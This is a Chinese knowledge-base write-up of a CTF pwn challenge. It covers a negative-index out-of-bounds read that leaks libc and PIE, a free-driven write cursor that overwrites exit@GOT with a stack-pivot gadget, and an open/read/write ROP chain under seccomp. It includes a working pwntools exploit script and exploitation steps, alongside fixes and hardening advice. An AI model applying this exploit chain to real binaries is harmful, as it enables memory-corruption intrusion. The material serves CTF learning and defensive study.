---
id: ctf-pwn-sequence-table-negative-index-exit-got-pivot-orw
title: 伪堆题 Sequence table：负索引 show 泄 stdout/prctl@GOT，free 推进连续写游标覆盖 exit@GOT 为 what+5 栈迁移 gadget 接 ORW
type: scenario
domain: ctf
path: ctf/pwn
technique: sequence-table-negative-index-exit-got-stack-pivot-orw
tags:
- ctf
- pwn
- negative-index
- oob-read
- got-overwrite
- stack-pivot
- seccomp
- orw
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1081
  verified_at: '2026-12-12T15:45:35+08:00'
  notes: 已对照原文与img 16/17/20/22/24/26/27/30/32/34核对；show负索引泄漏与GOT改写链条一致；修正-2泄漏来源为exit@GOT的exit@plt+6、scanf@GOT写回说明、PoC补回填充add与泄漏解析
url: /docs/ctf/pwn/ctf-pwn-sequence-table-negative-index-exit-got-pivot-orw/
draft: false
kb_aliases:
- Sequence table pwn
- 伪堆题
- show 负索引泄 stdout
- free 推进写游标
- exit@GOT 改 what+5
- pop rdi; pop rsp; ret 栈迁移
---

## 一句话结论

名为学生信息表的菜单题看似堆题，实则 show 的索引与 `0` 比较后按 `info + idx*0x40` 直接 `write`：输入负数即可越界读出 `_IO_2_1_stdout_`（idx=-1）与 `prctl@GOT` 起的 GOT 区（idx=-2，未调用的 `exit@GOT` 仍存 `exit@plt+6`），泄 libc 与 PIE；add 把三字段连续读入 bss，free 的簿记又把连续写游标推进到 GOT 区，于是再次 add 可在写回 `scanf@GOT` 的同时把 `exit@GOT` 改成二进制内 `what+5`（`pop rdi; pop rsp; ret`）；delete 走到 `exit@plt` 时栈被迁移到第一次 add 布置的 read-ROP 链上，读入完整 ORW 链（seccomp 禁 execve/execveat）读取 flag。

## 原理

- **负索引 show 越界读**：`show(a1, a2)` 中 `if (a2 < v3) invalid`，而调用方传入的 `a2` 恒为 0，索引来自 `atoi` 的有符号输入；随后 `write(1, (void*)((v3<<6)+a1), 0x10/0x20/0x10)`。`a1` 是 bss 上的 info 表基址，`v3` 为负时读指针前移：`-1` 命中 `_IO_2_1_stdout_` 指针（泄 libc），`-2` 从 `prctl@GOT[plt]` 起连续输出三段 GOT 数据，其中尚未被调用的 `exit@GOT` 仍存 PLT 桩 `exit@plt+6`（即 PIE+0x866），据此算 PIE 基址。
- **连续写游标**：`add` 把 ID/姓名/分数三次 `read` 写入 `info + (idx<<6) + 0/0x10/0x30`，写入位置由全局索引推进；`free` 路径同样更新该全局计数，使下一次 add 的落点向 GOT 方向移动（本题一次 add 加四次 free 后，下一次 add 的写入窗口覆盖 `scanf@GOT` 与 `exit@GOT`）。
- **一次 add 完成 GOT 改写**：第二字段 0x20 字节正好横跨两个 GOT 项：写入 `p64(scanf真实地址)+p64(what+5)`，前者写回 `scanf` 真实地址以保证后续菜单读取可用，后者把 `exit@GOT` 指向二进制内的 `what+5`。`what` 函数入口后第 5 字节起是 `pop rdi; pop rsp; ret`（反汇编 `what+5: pop rdi; what+6: pop rsp; what+7: ret`），`rsp` 被设成 info 基址。
- **预置 ROP 链**：第一次 add 写入的三段数据本身就是 ROP：`pop rdi; 0 / pop rsi; info+0x30 / pop rdx; 0x200 / read`，栈迁移后立即执行 `read(0, info+0x30, 0x200)`，等待攻击者送入完整 ORW。
- **为什么需要 ORW**：seccomp 规则对 `execve` 与 `execveat` 返回 KILL，只放行其余系统调用，因此用 `open/read/write` 直接打印 flag。
- **为什么成立**：菜单索引全程用有符号比较且只校验单边；连续写游标没有与 GOT 区做隔离；GOT 可写（Partial RELRO）且程序提供可控的 `exit` 路径与可利用的栈迁移 gadget。

## 触发条件

- 菜单题的 show/edit 索引用 `atoi` 且只做单边（与 0 或上界）比较，按 `基址 + idx*stride` 直接读写。
- add 类功能把用户数据连续写入 bss，且 free/delete 会修改同一写游标。
- Partial RELRO，GOT 可写；程序内有 `pop rsp` 类栈迁移 gadget（如 what+5）且 exit 路径可达。
- seccomp 禁 execve/execveat，需要 ORW。
- 已通过负索引至少获得一个 libc 指针与一个 PIE 指针。

## 利用步骤

1. 逆向确认 show 的索引来源与步长（本题 `idx<<6`，`a2=0` 只挡正越界）；运行 `show(-1)` 泄 `_IO_2_1_stdout_` 得 libc，`show(-2)` 在 `prctl@GOT` 起的输出中取 `exit@GOT` 的 PLT 桩地址（PIE+0x866）得 PIE 基址。
2. 第一次 `add` 布置 read-ROP：`pop rdi;0 / pop rsi;info+0x30 / pop rdx;0x200 / read`。
3. 连续 `free` 若干次，把连续写游标推进到 GOT 区；用 gdb 观察下一次 add 的落点，确认覆盖 `scanf@GOT` 与 `exit@GOT`。
4. 再次 `add` 写入 `p64(0)*2 / p64(scanf真实地址)+p64(what+5) / 'a'`：写回 scanf、把 exit@GOT 改成栈迁移 gadget。
5. 触发 delete（其末尾调用 `exit@plt`）；`what+5` 执行 `pop rdi; pop rsp; ret`，rsp 指向 info，开始执行预置 ROP 的 `read`。
6. 发送完整 ORW：`open("/flag")`、`read(3,buf,0x50)`、`write(1,buf,0x50)`，读取 flag。

## PoC

```python
show(-1); libc_base = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - libc.sym['_IO_2_1_stdout_']
show(-2)
for _ in range(3):  # 原文先丢弃 3 个 libc 指针，再取 exit@GOT 中的 exit@plt+6
    p.recvuntil(b'\x7f')
pie_base = u64(p.recv(8)[-6:].ljust(8, b'\x00')) - 0x866

# 第一次 add：预置 read-ROP 到 info
add(p64(rdi)+p64(0),
    p64(rsi)+p64(pie_base+0x2020C0+0x30)+p64(rdx)+p64(0x200),
    p64(read))

# 填充槽位后再 free 推进写游标，下一次 add 覆盖 GOT 区
add(b'c', b'c', b'c')
free(0); free(0); free(0); free(0)
add(p64(0)*2,
    p64(libc_base+libc.sym['__isoc99_scanf'])+p64(pie_base+0xf24),  # what+5
    b'a')
free(10)   # delete 内 exit@plt -> what+5 -> pop rsp -> info 上的 ROP

orw  = b'/flag\x00\x00\x00'
orw += p64(rdi)+p64(pie_base+0x2020C0+0x30)
orw += p64(rsi)+p64(0)
orw += p64(open)
orw += p64(rdi)+p64(3)+p64(rdx)+p64(0x50)
orw += p64(rsi)+p64(pie_base+0x2022c0+0x200)
orw += p64(read)
orw += p64(rdi)+p64(1)+p64(rdx)+p64(0x50)
orw += p64(rsi)+p64(pie_base+0x2022c0+0x200)
orw += p64(write)
s(orw)
```

## 变体与关联

- 变体：show 的步长可能是 8/0x10/0x40，负索引可命中 stdout、GOT、`.fini_array` 等不同对象，先 gdb 标定。
- 变体：若没有 `pop rsp` gadget，可把 exit@GOT 指向 `leave; ret` 或其它以 `[rbp]` 为栈的迁移点，或改打 `__free_hook`。
- 变体：写游标推进也可由 add 自身计数实现，free 只是让其回退/前移；关键是用 gdb 确认下一次写入落点。
- 关联：[[ctf-pwn-negative-index-pointer-array-stdout-freehook-system]]（负索引改 stdout 泄 libc + free_hook system）、[[ctf-pwn-negative-index-note-array-copy-reloc-leak-got-system]]（负索引 + GOT 改 system）、[[ctf-pwn-got-write-granularity-exit-got-loop-ret2system]]（另一种把 exit@GOT 改写成流程控制的思路）、[[ctf-pwn-http-api-delete-size-uaf-freehook-setcontext-orw]]（seccomp 下 setcontext 栈迁移 ORW）。
- 边界：Full RELRO、索引同时校验上下界、无 exit 路径或 GOT 与写游标隔离时该链不成立。

## 检测与防御

- 检测（逆向）：`atoi` + 单边比较 + `base + idx*stride` 直接读写；add 写入 bss 的连续游标可被 free 修改；二进制内有 `pop rdi; pop rsp; ret` 紧凑 gadget。
- 修复：索引使用无符号并校验 `0 <= idx < MAX`；连续写游标与敏感区（GOT）隔离并做边界断言；开启 Full RELRO/PIE。
- 加固：seccomp 之外还应保护 GOT（Full RELRO）与函数指针；编译 `-fstack-protector`、CET/Shadow Stack 可阻断栈迁移类 ROP。
